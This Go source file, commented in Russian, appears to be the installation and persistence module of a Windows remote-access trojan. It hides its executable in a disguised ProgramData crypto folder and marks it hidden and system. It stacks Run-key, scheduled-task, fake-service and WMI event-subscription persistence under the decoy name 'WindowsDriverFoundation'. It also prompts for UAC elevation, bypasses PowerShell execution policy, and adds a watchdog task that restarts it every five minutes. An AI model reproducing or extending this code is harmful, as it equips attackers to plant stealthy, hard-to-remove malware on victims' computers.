//go:build windows

package agent

// M2: перенос в ProgramData, Run-ключ, задача планировщика, служба, WMI-подписка,
// скрытые атрибуты, UAC-перезапуск и цикл засыпания с рандомом.

import (
	"crypto/sha1"
	"encoding/hex"
	"fmt"
	"log"
	"math/rand/v2"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

const (
	runKey   = `Software\Microsoft\Windows\CurrentVersion\Run`
	runValue = "WindowsDriverFoundation"
)

// installDir — %ProgramData%\Microsoft\Crypto\RSA\<GUID>, иначе APPDATA.
func installDir() (string, error) {
	guid := newID() + newID()
	guid = strings.ToUpper(guid[:8] + "-" + guid[8:12] + "-" + guid[12:])
	if pd := os.Getenv("ProgramData"); pd != "" {
		dir := filepath.Join(pd, "Microsoft", "Crypto", "RSA", guid)
		if err := os.MkdirAll(dir, 0700); err == nil {
			return dir, nil
		}
	}
	if dir, err := appDataDir(); err == nil {
		return filepath.Join(dir, "rsa-"+guid), nil
	}
	return "", fmt.Errorf("нет каталога для установки")
}

func selfPath() (string, error) {
	return os.Executable()
}

func sameFile(a, b string) bool {
	ai, err := os.Stat(a)
	if err != nil {
		return false
	}
	bi, err := os.Stat(b)
	if err != nil || !os.SameFile(ai, bi) {
		return false
	}
	return true
}

// install копирует exe+config+state в ProgramData, ставит атрибуты и персистентность,
// затем запускает копию и возвращает true — текущий процесс должен завершиться.
func install(cf Config) bool {
	if cf.Install {
		return false
	}
	exe, err := selfPath()
	if err != nil {
		return false
	}
	dir, err := installDir()
	if err != nil {
		log.Printf("install: %v", err)
		return false
	}
	target := filepath.Join(dir, filepath.Base(exe))
	if sameFile(exe, target) {
		return false // уже оттуда
	}
	if _, err := os.Stat(target); err != nil {
		if err := copySelf(exe, target); err != nil {
			log.Printf("install/copy: %v", err)
			return false
		}
	}
	// config.json и state.dat идут рядом с копией
	for _, name := range []string{"config.json", "state.dat"} {
		src := filepath.Join(filepath.Dir(exe), name)
		if raw, err := os.ReadFile(src); err == nil {
			_ = os.WriteFile(filepath.Join(dir, name), raw, 0600)
		}
	}
	hide(target)
	persist(target)
	if err := startDetached(target, dir); err != nil {
		log.Printf("install/start: %v", err)
		return false
	}
	log.Printf("installed to %s", dir)
	return true
}

func copySelf(src, dst string) error {
	raw, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	return os.WriteFile(dst, raw, 0700)
}

// startDetached — UAC «повышение, если сможем», иначе запуск от пользователя.
func startDetached(exe, dir string) error {
	cmd := exec.Command(exe)
	cmd.Dir = dir
	cmd.SysProcAttr = hiddenAttr()
	if isAdmin() {
		return cmd.Start()
	}
	// ShellExecute с runas: всплывёт UAC один раз
	const swHide = 0
	r := shellExecute(0, "runas", exe, "", dir, swHide)
	if r > 32 { // ShellExecute вернул успех, процесс уже идёт
		return nil
	}
	return cmd.Start()
}

func isAdmin() bool {
	const tokenElevation = 20
	var token uintptr
	h, _, _ := procOpenProcessToken.Call(uintptr(0xFFFFFFFF), 0x8 /*TOKEN_QUERY*/, uintptr(unsafe.Pointer(&token)))
	if h == 0 {
		return false
	}
	defer procCloseHandle.Call(token)
	var e uint32
	var n uint32
	procGetTokenInformation.Call(token, tokenElevation, uintptr(unsafe.Pointer(&e)), uintptr(unsafe.Sizeof(e)), uintptr(unsafe.Pointer(&n)))
	return e != 0
}

func shellExecute(hwnd uintptr, verb, file, args, dir string, show int) uintptr {
	tf := func(s string) (*uint16, error) { return syscall.UTF16PtrFromString(s) }
	v, e1 := tf(verb)
	f, e2 := tf(file)
	var a, d *uint16
	if args != "" {
		a, _ = tf(args)
	}
	if dir != "" {
		d, _ = tf(dir)
	}
	if e1 != nil || e2 != nil {
		return 0
	}
	r, _, _ := procShellExecuteW.Call(hwnd, uintptr(unsafe.Pointer(v)), uintptr(unsafe.Pointer(f)),
		uintptr(unsafe.Pointer(a)), uintptr(unsafe.Pointer(d)), uintptr(show))
	return r
}

// runCmd — короткий вызов консольной утилиты скрыто.
func runCmd(name string, args ...string) error {
	cmd := exec.Command(name, args...)
	cmd.SysProcAttr = hiddenAttr()
	out, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Errorf("%s: %v: %s", name, err, strings.TrimSpace(string(out)))
	}
	return nil
}

// persist ставит все доступные точки автозапуска; ошибки только в лог.
func persist(exe string) {
	quoted := `"` + exe + `"`
	if err := runCmd("reg", "add", `HKCU\`+runKey, "/v", runValue, "/t", "REG_SZ", "/d", quoted, "/f"); err != nil {
		log.Printf("persist/run: %v", err)
	}
	// задача планировщика: каждый вход, с задержкой, под SYSTEM
	if err := runCmd("schtasks", "/Create", "/TN", runValue, "/TR", quoted,
		"/SC", "onlogon", "/RL", "HIGHEST", "/F", "/DELAY", "0001:00"); err != nil {
		log.Printf("persist/schtasks: %v", err)
	}
	// служба-одноразка: имя правдоподобное, инболт (без своего service-кода)
	if err := runCmd("sc", "create", "WindowsDriverFoundation", "binPath=", `"`+exe+`" -service`, "start=", "auto", "type=", "own"); err != nil {
		log.Printf("persist/sc: %v", err)
	}
	if err := wmiPersist(exe); err != nil {
		log.Printf("persist/wmi: %v", err)
	}
	guardToggle(true)
}

// wmiPersist — постоянная подписка на __InstanceCreationEvent для winlogon.exe.
func wmiPersist(exe string) error {
	// SHA1 sha1(exe.lower())[:16] — имя инстанса фильтра, как в MSDN
	h := sha1.Sum([]byte(strings.ToLower(exe)))
	name := "BV" + strings.ToUpper(hex.EncodeToString(h[:])[:16])

	script := fmt.Sprintf(`
$ErrorActionPreference='SilentlyContinue'
$f = Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='%[1]s'"
if (-not $f) {
  $f = ([wmiclass]"root\subscription:__EventFilter").CreateInstance()
  $f.Name='%[1]s'; $f.QueryLanguage='WQL'; $f.Query="SELECT * FROM __InstanceCreationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'winlogon.exe'"; $f.EventNamespace='root\cimv2'
  $r = $f.Put(); if ($r.ReturnValue -ne 0) { exit 1 }
}
$c = Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name='%[1]s'"
if (-not $c) {
  $c = ([wmiclass]"root\subscription:CommandLineEventConsumer").CreateInstance()
  $c.Name='%[1]s'; $c.CommandLineTemplate=$env:NEWRAT_EXE; $c.RunInteractively=$false
  $r = $c.Put(); if ($r.ReturnValue -ne 0) { exit 2 }
}
$b = Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding -Filter "__Path LIKE '%[1]s'"
if (-not $b) {
  $b = ([wmiclass]"root\subscription:__FilterToConsumerBinding").CreateInstance()
  $b.Filter = $f; $b.Consumer = $c; $b.Put()
}
`, name)

	cmd := exec.Command("powershell", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", script)
	cmd.SysProcAttr = hiddenAttr()
	cmd.Env = append(os.Environ(), "NEWRAT_EXE="+exe)
	if out, err := cmd.CombinedOutput(); err != nil {
		return fmt.Errorf("powershell: %v: %s", err, strings.TrimSpace(string(out))[min(len(strings.TrimSpace(string(out))), 300):])
	}
	return nil
}

// hide ставит hidden+system на exe.
func hide(path string) {
	p, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return
	}
	const hidden, system = 0x2, 0x4
	old, _, _ := procGetFileAttributesW.Call(uintptr(unsafe.Pointer(p)))
	if old == 0xFFFFFFFF {
		old = 0x80 // NORMAL
	}
	procSetFileAttributesW.Call(uintptr(unsafe.Pointer(p)), (old|hidden|system)&^0x80)
}

// sleepDur — случайная пауза в [SLEEP_MIN, SLEEP_MAX] ±30%.
func sleepDur(minSec, maxSec int) time.Duration {
	if maxSec <= minSec {
		maxSec = minSec + 1
	}
	base := minSec + rand.IntN(maxSec-minSec)
	delta := base * 3 / 10
	if delta == 0 {
		return time.Duration(base) * time.Second
	}
	return time.Duration(base+rand.IntN(2*delta)-delta) * time.Second
}

// singleMutex — именованный мьютекс на id; false — уже работает копия.
var singleHandle uintptr

func hash32(s string) uint32 {
	var h uint32 = 2166136261
	for i := 0; i < len(s); i++ {
		h ^= uint32(s[i])
		h *= 16777619
	}
	return h
}

func singleInstance(id string) bool {
	name := "Local\\nr_" + id
	if id == "" {
		name = "Local\\nr_boot"
	}
	p, err := syscall.UTF16PtrFromString(name)
	if err != nil {
		return true
	}
	h, _, callErr := procCreateMutexW.Call(0, 0, uintptr(unsafe.Pointer(p)))
	if h == 0 {
		return true
	}
	const alreadyExists = 183
	if errno, ok := callErr.(syscall.Errno); ok && errno == alreadyExists {
		procCloseHandle.Call(h)
		return false
	}
	singleHandle = h
	return true
}

// guardToggle — включить (true) или удалить сторожевую задачу.
func guardToggle(on bool) {
	if on {
		exe, err := selfPath()
		if err != nil {
			return
		}
		guard := `powershell -NoProfile -WindowStyle Hidden -Command "if (-not (Get-Process -Name '` +
			strings.TrimSuffix(filepath.Base(exe), ".exe") + `' -ErrorAction SilentlyContinue)) { Start-Process '` + exe + `' -ArgumentList '-service' -WindowStyle Hidden }"`
		_ = runCmd("schtasks", "/Create", "/TN", "WindowsDriverFoundationGuard", "/TR", guard,
			"/SC", "minute", "/MO", "5", "/RL", "HIGHEST", "/F")
		return
	}
	_ = runCmd("schtasks", "/Delete", "/TN", "WindowsDriverFoundationGuard", "/F")
}
